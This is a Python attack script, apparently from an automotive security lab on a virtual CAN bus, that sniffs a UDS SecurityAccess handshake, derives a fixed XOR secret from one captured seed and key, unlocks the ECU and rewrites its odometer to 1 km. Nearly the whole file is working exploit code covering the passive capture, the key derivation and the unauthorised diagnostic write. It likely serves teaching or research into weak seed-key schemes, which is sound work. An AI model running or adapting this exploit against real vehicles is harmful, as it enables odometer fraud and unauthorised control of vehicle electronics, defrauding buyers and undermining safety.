#!/usr/bin/env python3
"""Attack 1: break the weak SecurityAccess by eavesdropping.

The ECU's unlock is  key = seed XOR secret  with a fixed 16-bit secret.
Because seed and key both travel in clear on the bus, ONE captured
handshake reveals the secret:  secret = seed XOR key.

This script:
  1. passively sniffs the bus (raw CAN) for a 27 (SecurityAccess) exchange,
  2. recovers the secret,
  3. then actively unlocks the ECU itself using a fresh seed,
  4. and proves control by rewriting the odometer.

Run a legitimate unlock once (e.g. in uds_client.py: 10 03, 27 01, key XXXX,
27 02 ..) while this is listening.  No knowledge of the secret is needed here.
"""

import socket
import struct
import sys
import time

RESP_ID = 0x7E8   # ECU -> tester (seed lives here)
REQ_ID = 0x7E0    # tester -> ECU (key lives here)

# struct of a classic CAN frame as SocketCAN delivers it (16 bytes).
CAN_FRAME_FMT = "=IB3x8s"
CAN_FRAME_SIZE = struct.calcsize(CAN_FRAME_FMT)


def open_raw(iface):
    s = socket.socket(socket.AF_CAN, socket.SOCK_RAW, socket.CAN_RAW)
    s.bind((iface,))
    return s


def parse(frame):
    can_id, length, data = struct.unpack(CAN_FRAME_FMT, frame)
    return can_id & socket.CAN_SFF_MASK, length, data[:length]


def sniff_secret(iface, timeout=60.0):
    """Listen until we have seen both a seed and a key; return the secret."""
    sock = open_raw(iface)
    sock.settimeout(timeout)
    seed = key = None
    print(f"[sniff] listening on {iface} for a SecurityAccess exchange ...")
    while seed is None or key is None:
        try:
            raw = sock.recv(CAN_FRAME_SIZE)
        except socket.timeout:
            print("[sniff] gave up: no handshake seen")
            sock.close()
            return None
        can_id, _, data = parse(raw)
        # ISO-TP single frame: data[0] = 0x04, then the UDS payload.
        if can_id == RESP_ID and len(data) >= 5 and data[1] == 0x67 and data[2] == 0x01:
            seed = (data[3] << 8) | data[4]
            print(f"[sniff] captured seed = {seed:04X}")
        elif can_id == REQ_ID and len(data) >= 5 and data[1] == 0x27 and data[2] == 0x02:
            key = (data[3] << 8) | data[4]
            print(f"[sniff] captured key  = {key:04X}")
    sock.close()
    secret = seed ^ key
    print(f"[sniff] RECOVERED SECRET = {secret:04X}")
    return secret


def isotp(iface, tx=REQ_ID, rx=RESP_ID):
    s = socket.socket(socket.AF_CAN, socket.SOCK_DGRAM, socket.CAN_ISOTP)
    s.bind((iface, rx, tx))
    s.settimeout(1.0)
    return s


def exploit(iface, secret):
    """Use the recovered secret to unlock and rewrite the odometer."""
    s = isotp(iface)
    s.send(bytes([0x10, 0x03]))          # extended session
    s.recv(64)
    s.send(bytes([0x27, 0x01]))          # ask for a fresh seed
    seed_resp = s.recv(64)
    seed = (seed_resp[2] << 8) | seed_resp[3]
    key = seed ^ secret                  # we know the secret now
    s.send(bytes([0x27, 0x02, key >> 8, key & 0xFF]))
    if s.recv(64) != bytes([0x67, 0x02]):
        print("[exploit] unlock failed")
        return False
    print(f"[exploit] unlocked with seed {seed:04X}, key {key:04X}")
    s.send(bytes([0x2E, 0x01, 0x01, 0x00, 0x00, 0x00, 0x01]))  # odometer = 1 km
    ok = s.recv(64)[:1] == bytes([0x6E])
    print("[exploit] odometer rewritten to 1 km" if ok else "[exploit] write failed")
    s.close()
    return ok


def main():
    iface = sys.argv[1] if len(sys.argv) > 1 else "vcan0"
    secret = sniff_secret(iface)
    if secret is None:
        sys.exit(1)
    time.sleep(0.2)
    exploit(iface, secret)


if __name__ == "__main__":
    main()
